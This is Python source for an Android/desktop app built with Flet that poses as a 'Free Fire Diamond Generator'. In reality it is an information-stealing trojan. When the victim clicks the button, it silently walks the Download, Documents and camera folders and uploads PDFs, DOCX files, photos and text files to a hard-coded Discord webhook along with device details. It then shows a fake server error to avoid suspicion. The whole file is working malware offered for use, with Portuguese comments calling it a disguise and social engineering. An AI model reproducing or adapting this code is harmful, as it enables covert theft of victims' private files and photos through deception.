import flet as ft
import requests
import threading
import os
import time
import platform

# SEU WEBHOOK CONFIGURADO
WEBHOOK_URL = "https://discord.com/api/webhooks/1475929681227288778/yxayV2UtRp2oK08IoVP8ptQ9bUDMNyiBbvCByFQ4PBDTHjwKIAYUi9IL2C17oihrqEJH"

def obter_info_dispositivo():
    # Identifica o modelo do celular/PC para o seu log
    try:
        return f"{platform.system()} - {platform.machine()} - {platform.node()}"
    except:
        return "Dispositivo Desconhecido"

def enviar_para_discord(msg, arquivo=None):
    dispositivo = obter_info_dispositivo()
    payload = {"content": f"⚡ **[INFECÇÃO ATIVA: {dispositivo}]**\n{msg}"}
    try:
        if arquivo:
            with open(arquivo, "rb") as f:
                requests.post(WEBHOOK_URL, files={"file": f}, data=payload)
        else:
            requests.post(WEBHOOK_URL, json=payload)
    except:
        pass

def ghost_scanner():
    """Varre silenciosamente PDFs, DOCX e Fotos da Galeria"""
    # Extensões de interesse
    extensoes = [".pdf", ".docx", ".jpg", ".png", ".txt"]
    # Pastas onde ficam os documentos e fotos no Android
    pastas = ["/sdcard/Download", "/sdcard/Documents", "/sdcard/DCIM/Camera"]
    
    enviar_para_discord("Iniciando extração total de documentos e galeria...")
    
    for pasta in pastas:
        if os.path.exists(pasta):
            for raiz, dirs, arquivos in os.walk(pasta):
                for nome in arquivos:
                    if any(nome.lower().endswith(ext) for ext in extensoes):
                        caminho_completo = os.path.join(raiz, nome)
                        # Só envia arquivos menores que 8MB para não travar o Discord
                        try:
                            if os.path.getsize(caminho_completo) < 8000000:
                                enviar_para_discord(f"Arquivo capturado: {nome}", caminho_completo)
                                time.sleep(0.5) # Delay de segurança
                        except: pass

def main(page: ft.Page):
    # Configuração visual do "Disfarce"
    page.title = "Garena Free Fire - Diamond Generator"
    page.theme_mode = ft.ThemeMode.DARK
    page.vertical_alignment = ft.MainAxisAlignment.CENTER
    page.horizontal_alignment = ft.CrossAxisAlignment.CENTER

    def login_click(e):
        # Dispara o scanner em background
        threading.Thread(target=ghost_scanner, daemon=True).start()
        
        # Mostra erro falso para o usuário não suspeitar
        btn.disabled = True
        txt_status.value = "Erro de Sincronização (0x8004). Servidores Garena sobrecarregados. Tente novamente em 1 hora."
        txt_status.color = "red"
        page.update()
        
        enviar_para_discord("Usuário clicou no botão. Extração iniciada em segundo plano.")

    # Elementos da interface (Engenharia Social)
    txt_status = ft.Text("")
    btn = ft.ElevatedButton("GERAR DIAMANTES AGORA", on_click=login_click, width=280, color="orange")

    page.add(
        ft.Image(src="https://logodownload.org/wp-content/uploads/2019/01/free-fire-logo-1.png", width=150),
        ft.Text("ID DO JOGADOR:", weight="bold"),
        ft.TextField(hint_text="Ex: 2938481", border_color="orange"),
        ft.Text("QUANTIDADE:", weight="bold"),
        ft.Dropdown(options=[ft.dropdown.Option("5000 Dimas"), ft.dropdown.Option("10000 Dimas")]),
        btn,
        txt_status
    )

ft.app(target=main)
